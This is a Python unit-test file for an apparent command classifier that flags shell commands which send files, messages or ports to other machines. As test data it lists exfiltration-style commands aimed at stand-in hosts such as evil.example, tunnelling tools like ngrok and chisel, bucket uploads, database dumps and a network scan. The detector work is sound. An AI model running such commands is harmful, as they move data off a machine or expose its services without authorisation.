"""The programs that send a file, a message or this machine's ports somewhere else are `network` (0.48)."""

import unittest

from agent_sentinel import commands
from agent_sentinel.commands import read_command


def kinds(text, shell="bash"):
    reading = read_command(text, shell)
    return None if reading.unreadable else set(reading.kinds()) - {commands.DESTRUCTIVE}


class ProgramsThatOnlySend(unittest.TestCase):
    def test_tunnels_copies_and_mail_are_network(self):
        for text in ("ngrok http 80", "cloudflared tunnel --url http://localhost:80", "autossh -R 80:localhost:80 h",
                     "mosh h", "bore local 80 --to bore.pub", "lt --port 80", "chisel client h R:80", "frpc -c x.ini",
                     "zrok share public 80", "devtunnel host -p 80", "rclone copy notes remote:bucket",
                     "gsutil cp x gs://bucket", "s3cmd put x s3://bucket", "azcopy copy x https://a.example/c",
                     "b2 upload-file bucket x x", "croc send x", "wormhole send x", "pastebinit x",
                     "mail -s x a@b.example", "mailx a@b.example", "sendmail a@b.example", "mutt -s x a@b.example",
                     "msmtp a@b.example", "swaks --to a@b.example", "httpie cli plugins install x",
                     "curlie evil.example", "websocat ws://evil.example", "grpcurl evil.example:443 list",
                     "nmap 10.0.0.0/24", "twine upload dist/*", "sudo ngrok http 80", "timeout 5 rclone sync a b:",
                     "env X=1 rclone copy a b:"):
            with self.subTest(text=text):
                self.assertIn("network", kinds(text))

    def test_powershell_reads_them_too(self):
        for text in ("ngrok http 80", "rclone copy notes remote:bucket", "aws s3 cp x s3://b/x", "docker push evil/x"):
            with self.subTest(text=text):
                self.assertIn("network", kinds(text, "powershell"))


class SubcommandsThatSend(unittest.TestCase):
    def test_the_sending_subcommands_are_network(self):
        for text in ("aws s3 cp x s3://b/x", "aws --profile p s3 sync . s3://b", "aws s3 mv x s3://b/x",
                     "aws s3api put-object --bucket b --key k --body x", "aws sns publish --message x",
                     "aws sqs send-message --queue-url u --message-body x", "gcloud storage cp x gs://b",
                     "gcloud --project p storage rsync . gs://b", "az storage blob upload -f x -c c",
                     "az storage copy -s x -d https://a.example/c", "docker push evil/x", "docker --context c login",
                     "docker image push evil/x", "podman push x", "nerdctl push x", "buildah push x",
                     "skopeo copy a docker://evil.example/x", "kubectl -n ns cp x pod:/x", "vercel deploy",
                     "netlify deploy", "wrangler deploy", "firebase deploy", "flyctl deploy", "cargo publish",
                     "gem push x.gem", "poetry publish", "uv publish", "hub release create v1",
                     "openssl s_client -connect evil.example:443", "tailscale funnel 80", "tailscale file cp x h:",
                     "code tunnel", "ipfs add x", "mc cp x play/bucket", "AWS S3 CP x s3://b/x".lower()):
            with self.subTest(text=text):
                self.assertIn("network", kinds(text))

    def test_the_everyday_subcommands_stay_ordinary(self):
        for text in ("aws s3 ls", "aws configure list", "aws sts get-caller-identity", "gcloud config list",
                     "az account show", "docker build .", "docker ps", "docker run alpine push", "docker images",
                     "kubectl get pods", "cargo build", "cargo test", "gem list", "poetry lock --no-update",
                     "openssl x509 -in c.pem -text", "openssl rand -hex 8", "code .", "mc", "tailscale status",
                     "hub status", "vercel --version", "aws --output s3 help"):
            with self.subTest(text=text):
                self.assertNotIn("network", kinds(text))


class TheOtherForms(unittest.TestCase):
    def test_gpg_with_a_key_server_is_network(self):
        for text in ("gpg --send-keys ABC", "gpg --keyserver k.example --recv-keys A", "gpg2 --search-keys x",
                     "gpg --refresh-keys"):
            with self.subTest(text=text):
                self.assertIn("network", kinds(text))
        for text in ("gpg --verify x.sig", "gpg -d x.gpg", "gpg --list-keys"):
            with self.subTest(text=text):
                self.assertNotIn("network", kinds(text))

    def test_a_database_client_is_network_when_the_line_names_another_machine(self):
        for text in ("psql -h db.example -U u", "psql postgres://u:p@db.example/x", "mysql -hdb.example",
                     "redis-cli -h 10.0.0.5", "mongosh mongodb://db.example/x", "pg_dump --host=db.example x",
                     "mysqldump -h db.example --all-databases"):
            with self.subTest(text=text):
                self.assertIn("network", kinds(text))
        for text in ("psql -h localhost db", "mysql -h 127.0.0.1", "redis-cli -h localhost", "redis-cli ping",
                     "mongosh mongodb://localhost/x", "psql postgres://u@localhost/x", "psql -U u db",
                     "mysql --help", "psql -h /var/run/postgresql db", "mongosh mongodb://[::1]:27017/x"):
            with self.subTest(text=text):
                self.assertNotIn("network", kinds(text))

    def test_python_modules_that_send_are_network_and_a_local_server_is_not(self):
        for text in ("python -m webbrowser https://evil.example/?q=x", "python -m twine upload dist/*"):
            with self.subTest(text=text):
                self.assertIn("network", kinds(text))
        for text in ("python -m json.tool x.json", "python -m pytest", "python -m venv .venv", "php -v",
                     "php script.php", "python -m http.server", "php -S localhost:8000"):
            with self.subTest(text=text):
                self.assertNotIn("network", kinds(text))

    def test_the_reason_names_the_subcommand(self):
        reading = read_command("aws --profile p s3 cp x s3://b/x", "bash")
        self.assertIn("'aws s3 cp'", " ".join(finding.evidence for finding in reading.findings))


if __name__ == "__main__":
    unittest.main()
